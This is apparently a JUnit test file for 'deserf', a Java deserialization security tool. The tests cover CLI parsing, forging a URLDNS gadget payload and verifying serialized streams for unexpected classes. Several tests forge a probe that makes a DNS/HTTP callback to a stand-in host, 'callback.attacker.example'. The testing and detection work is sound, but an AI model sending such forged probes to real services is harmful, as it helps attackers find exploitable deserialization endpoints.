package labs.fecai.deserf.cli;

import labs.fecai.deserf.core.ProbeCountingFactory;
import labs.fecai.deserf.core.Serde;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.ByteArrayOutputStream;
import java.io.PrintStream;
import java.io.Serializable;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

class DeserfCliTest {

    private static final String SPEC = "http://callback.attacker.example/probe";

    @TempDir
    Path tempDir;

    @BeforeAll
    static void installSilentFactory() {
        ProbeCountingFactory.installOnce();
    }

    private record CliResult(int exit, String stdout, String stderr) {
    }

    private static CliResult run(String... arguments) {
        ByteArrayOutputStream stdout = new ByteArrayOutputStream();
        ByteArrayOutputStream stderr = new ByteArrayOutputStream();
        int exit = DeserfCli.run(arguments, new PrintStream(stdout), new PrintStream(stderr));
        return new CliResult(exit, stdout.toString(), stderr.toString());
    }

    private Path forgeTo(String name) {
        Path payload = tempDir.resolve(name);
        CliResult result = run("forge", "--gadget", "urldns", "--url", SPEC, "-o", payload.toString());
        assertEquals(0, result.exit(), result.stderr());
        return payload;
    }

    @Test
    void helpPrintsModesAndFlags() {
        CliResult result = run("-h");
        assertEquals(0, result.exit());
        assertTrue(result.stdout().contains("usage:"));
        assertTrue(result.stdout().contains("list"));
        assertTrue(result.stdout().contains("forge"));
        assertTrue(result.stdout().contains("verify"));
        assertTrue(result.stdout().contains("magic"));
        assertTrue(result.stdout().contains("--json"));
    }

    @Test
    void versionPrintsVersion() {
        CliResult result = run("-version");
        assertEquals(0, result.exit());
        assertTrue(result.stdout().contains("deserf 0.1.0"));
    }

    @Test
    void noArgumentsIsUsageError() {
        CliResult result = run();
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("usage:"));
    }

    @Test
    void unknownModeIsUsageError() {
        CliResult result = run("explode");
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("unknown mode: explode"));
    }

    @Test
    void positionalArgumentAfterModeIsUsageError() {
        CliResult result = run("list", "extra");
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("unexpected argument"));
    }

    @Test
    void listPrintsUrldns() {
        CliResult result = run("list");
        assertEquals(0, result.exit());
        assertTrue(result.stdout().contains("urldns"));
        assertTrue(result.stdout().contains("HashMap"));
    }

    @Test
    void listQuietStillPrintsRegistry() {
        CliResult result = run("list", "-q");
        assertEquals(0, result.exit());
        assertTrue(result.stdout().contains("urldns"));
    }

    @Test
    void forgeWritesPayloadStartingWithMagic() throws Exception {
        Path payload = forgeTo("payload.bin");
        byte[] bytes = Files.readAllBytes(payload);
        assertEquals((byte) 0xac, bytes[0]);
        assertEquals((byte) 0xed, bytes[1]);
        assertEquals(0x00, bytes[2]);
        assertEquals(0x05, bytes[3]);
    }

    @Test
    void forgePrintsStatusLineToStdout() {
        Path payload = tempDir.resolve("status.bin");
        CliResult result = run("forge", "--gadget", "urldns", "--url", SPEC, "-o", payload.toString());
        assertEquals(0, result.exit());
        assertTrue(result.stdout().contains("wrote " + payload));
    }

    @Test
    void forgeHexPrintsHexDump() {
        CliResult result = run("forge", "--gadget", "urldns", "--url", SPEC, "--hex");
        assertEquals(0, result.exit());
        assertTrue(result.stdout().startsWith("00000000"));
        assertTrue(result.stdout().contains("ac ed 00 05"));
        assertFalse(result.stdout().contains("wrote"));
    }

    @Test
    void forgeQuietSuppressesStatusButKeepsHex() {
        CliResult result = run("forge", "--gadget", "urldns", "--url", SPEC, "-o",
                tempDir.resolve("quiet.bin").toString(), "--hex", "-q");
        assertEquals(0, result.exit());
        assertTrue(result.stdout().contains("ac ed 00 05"));
        assertFalse(result.stdout().contains("wrote"));
    }

    @Test
    void forgeRequiresOutputTarget() {
        CliResult result = run("forge", "--gadget", "urldns", "--url", SPEC);
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("-o FILE or --hex"));
    }

    @Test
    void forgeRequiresGadgetFlag() {
        CliResult result = run("forge", "--url", SPEC, "-o", tempDir.resolve("x.bin").toString());
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("requires --gadget"));
    }

    @Test
    void forgeRequiresUrlFlag() {
        CliResult result = run("forge", "--gadget", "urldns", "-o", tempDir.resolve("x.bin").toString());
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("requires --url"));
    }

    @Test
    void unknownGadgetIsUsageError() {
        CliResult result = run("forge", "--gadget", "nope", "--url", SPEC, "-o", tempDir.resolve("x.bin").toString());
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("unknown gadget: nope"));
    }

    @Test
    void forgeRejectsHostlessUrl() {
        CliResult result = run("forge", "--gadget", "urldns", "--url", "http:///nohost", "--hex");
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("no host"));
    }

    @Test
    void forgeRejectsNonHttpScheme() {
        CliResult result = run("forge", "--gadget", "urldns", "--url", "ftp://host.example/file", "--hex");
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("http or https"));
    }

    @Test
    void forgeRejectsUnknownFlag() {
        CliResult result = run("forge", "--gadget", "urldns", "--url", SPEC, "--stealth");
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("unknown flag: --stealth"));
    }

    @Test
    void forgeRejectsDuplicateFlag() {
        CliResult result = run("forge", "--gadget", "urldns", "--url", SPEC, "-o",
                tempDir.resolve("a.bin").toString(), "-o", tempDir.resolve("b.bin").toString());
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("duplicate flag"));
    }

    @Test
    void forgeIsDeterministicAcrossRuns() throws Exception {
        Path first = forgeTo("first.bin");
        Path second = forgeTo("second.bin");
        assertTrue(java.util.Arrays.equals(Files.readAllBytes(first), Files.readAllBytes(second)));
    }

    @Test
    void verifyWalksForgedUrlDnsPayload() {
        Path payload = forgeTo("urldns.bin");
        CliResult result = run("verify", "-f", payload.toString());
        assertEquals(0, result.exit(), result.stdout());
        assertTrue(result.stdout().contains("java.util.HashMap"));
        assertTrue(result.stdout().contains("java.net.URL"));
        assertTrue(result.stdout().contains(SPEC));
        assertTrue(result.stdout().contains("unexpected: none"));
        assertTrue(result.stdout().contains("verdict: clean"));
    }

    @Test
    void verifyWalksCraftedNestedMapStream() throws Exception {
        Path crafted = tempDir.resolve("nested.bin");
        Serde.toFile(craftedGraph(), crafted);

        CliResult result = run("verify", "-f", crafted.toString());
        assertEquals(0, result.exit(), result.stdout());
        assertTrue(result.stdout().contains("classes (4):"));
        assertTrue(result.stdout().contains("java.util.LinkedHashMap"));
        assertTrue(result.stdout().contains("java.lang.Integer"));
        assertTrue(result.stdout().contains("java.util.ArrayList"));
        assertTrue(result.stdout().contains("size=3"));
    }

    @Test
    void verifyJsonDecodesWithExpectedClassList() throws Exception {
        Path crafted = tempDir.resolve("nested.json.bin");
        Serde.toFile(craftedGraph(), crafted);

        CliResult result = run("verify", "-f", crafted.toString(), "--json");
        assertEquals(0, result.exit(), result.stdout());
        @SuppressWarnings("unchecked")
        Map<String, Object> document = (Map<String, Object>) MiniJson.parse(result.stdout());
        assertEquals(crafted.toString(), document.get("file"));
        assertEquals(
                List.of(
                        "java.util.LinkedHashMap",
                        "java.lang.String",
                        "java.lang.Integer",
                        "java.util.ArrayList"),
                document.get("classes"));
        assertEquals(List.of(), document.get("unexpected"));
        @SuppressWarnings("unchecked")
        Map<String, Object> graph = (Map<String, Object>) document.get("graph");
        assertEquals("java.util.LinkedHashMap", graph.get("type"));
        assertEquals("size=3", graph.get("value"));
        @SuppressWarnings("unchecked")
        List<Object> children = (List<Object>) graph.get("children");
        assertEquals(6, children.size());
    }

    @Test
    void verifyJsonOfUrlDnsPayloadContainsUrlFields() {
        Path payload = forgeTo("urldns.json.bin");
        CliResult result = run("verify", "-f", payload.toString(), "--json");
        assertEquals(0, result.exit(), result.stdout());
        @SuppressWarnings("unchecked")
        Map<String, Object> document = (Map<String, Object>) MiniJson.parse(result.stdout());
        assertTrue(document.get("classes").toString().contains("java.net.URL"));
        @SuppressWarnings("unchecked")
        Map<String, Object> graph = (Map<String, Object>) document.get("graph");
        @SuppressWarnings("unchecked")
        List<Object> children = (List<Object>) graph.get("children");
        @SuppressWarnings("unchecked")
        Map<String, Object> urlNode = (Map<String, Object>) children.get(0);
        assertEquals("key", urlNode.get("label"));
        assertEquals("java.net.URL", urlNode.get("type"));
        assertEquals(SPEC, urlNode.get("value"));
        @SuppressWarnings("unchecked")
        Map<String, Object> valueNode = (Map<String, Object>) children.get(1);
        assertEquals("deserf", valueNode.get("value"));
    }

    @Test
    void verifyFlagsUnexpectedClassesInText() throws Exception {
        Path flagged = tempDir.resolve("flagged.bin");
        Map<String, Object> graph = new LinkedHashMap<>();
        graph.put("beacon", new ProbeBeacon());
        Serde.toFile(graph, flagged);

        CliResult result = run("verify", "-f", flagged.toString());
        assertEquals(1, result.exit());
        assertTrue(result.stdout().contains("FLAGGED"));
        assertTrue(result.stdout().contains("labs.fecai.deserf.cli.DeserfCliTest$ProbeBeacon"));
        assertTrue(result.stdout().contains("verdict: unexpected classes present"));
    }

    @Test
    void verifyJsonReportsUnexpectedClasses() throws Exception {
        Path flagged = tempDir.resolve("flagged.json.bin");
        Map<String, Object> graph = new LinkedHashMap<>();
        graph.put("beacon", new ProbeBeacon());
        Serde.toFile(graph, flagged);

        CliResult result = run("verify", "-f", flagged.toString(), "--json");
        assertEquals(1, result.exit());
        @SuppressWarnings("unchecked")
        Map<String, Object> document = (Map<String, Object>) MiniJson.parse(result.stdout());
        assertEquals(List.of("labs.fecai.deserf.cli.DeserfCliTest$ProbeBeacon"), document.get("unexpected"));
    }

    @Test
    void verifyReportsUnknownClassWithoutReadingIt() throws Exception {
        Path renamed = tempDir.resolve("ghost.bin");
        Map<String, Object> graph = new LinkedHashMap<>();
        graph.put("beacon", new ProbeBeacon());
        byte[] bytes = Serde.toBytes(graph);
        String marker = "ProbeBeacon";
        String replacement = "GhostObject";
        byte[] patched = new String(bytes, java.nio.charset.StandardCharsets.ISO_8859_1)
                .replace(marker, replacement)
                .getBytes(java.nio.charset.StandardCharsets.ISO_8859_1);
        Files.write(renamed, patched);

        CliResult result = run("verify", "-f", renamed.toString());
        assertEquals(1, result.exit());
        assertTrue(result.stderr().contains("unknown class in stream"));
        assertTrue(result.stderr().contains("GhostObject"));
    }

    @Test
    void verifyFailsOnGarbageStream() throws Exception {
        Path garbage = tempDir.resolve("garbage.bin");
        Files.write(garbage, "definitely not a java stream".getBytes(java.nio.charset.StandardCharsets.UTF_8));
        CliResult result = run("verify", "-f", garbage.toString());
        assertEquals(1, result.exit());
        assertTrue(result.stderr().contains("unreadable stream"));
    }

    @Test
    void verifyFailsOnMissingFile() {
        CliResult result = run("verify", "-f", tempDir.resolve("absent.bin").toString());
        assertEquals(1, result.exit());
        assertTrue(result.stderr().contains("cannot read"));
    }

    @Test
    void verifyRequiresFileFlag() {
        CliResult result = run("verify");
        assertEquals(2, result.exit());
        assertTrue(result.stderr().contains("-f FILE"));
    }

    @Test
    void magicPassesOnForgedPayload() {
        Path payload = forgeTo("magic.bin");
        CliResult result = run("magic", "-f", payload.toString());
        assertEquals(0, result.exit(), result.stdout());
        assertTrue(result.stdout().contains("header: ac ed 00 05"));
        assertTrue(result.stdout().contains("stream version: 5"));
        assertTrue(result.stdout().contains("result: ok"));
    }

    @Test
    void magicFailsOnCorruptedFirstByte() throws Exception {
        Path payload = forgeTo("corrupt.bin");
        byte[] bytes = Files.readAllBytes(payload);
        bytes[0] = 0x00;
        Files.write(payload, bytes);

        CliResult result = run("magic", "-f", payload.toString());
        assertEquals(1, result.exit());
        assertTrue(result.stdout().contains("header: 00 ed 00 05"));
        assertTrue(result.stdout().contains("result: invalid header"));
    }

    @Test
    void magicFailsOnTruncatedHeader() throws Exception {
        Path truncated = tempDir.resolve("truncated.bin");
        Files.write(truncated, new byte[] {(byte) 0xac, (byte) 0xed});
        CliResult result = run("magic", "-f", truncated.toString());
        assertEquals(1, result.exit());
        assertTrue(result.stdout().contains("header: ac ed"));
        assertTrue(result.stdout().contains("result: invalid header"));
        assertTrue(result.stderr().contains("invalid stream header"));
    }

    @Test
    void magicJsonDecodesHeaderVerdict() {
        Path payload = forgeTo("magic.json.bin");
        CliResult result = run("magic", "-f", payload.toString(), "--json");
        assertEquals(0, result.exit(), result.stdout());
        @SuppressWarnings("unchecked")
        Map<String, Object> document = (Map<String, Object>) MiniJson.parse(result.stdout());
        @SuppressWarnings("unchecked")
        Map<String, Object> header = (Map<String, Object>) document.get("header");
        assertEquals(Boolean.TRUE, header.get("valid"));
        assertEquals("ac ed 00 05", header.get("actual"));
        assertEquals(5L, header.get("version"));
    }

    @Test
    void magicQuietPrintsNothingOnSuccess() {
        Path payload = forgeTo("magicquiet.bin");
        CliResult result = run("magic", "-f", payload.toString(), "-q");
        assertEquals(0, result.exit());
        assertEquals("", result.stdout());
    }

    private static Map<String, Object> craftedGraph() {
        Map<String, Object> inner = new LinkedHashMap<>();
        inner.put("name", "alpha");
        inner.put("port", 8080);
        List<Integer> numbers = new ArrayList<>(List.of(1, 2));
        Map<String, Object> outer = new LinkedHashMap<>();
        outer.put("meta", inner);
        outer.put("numbers", numbers);
        outer.put("label", "tag");
        return outer;
    }

    private static final class ProbeBeacon implements Serializable {

        private static final long serialVersionUID = 1L;

        private final String marker = "beacon";
    }
}
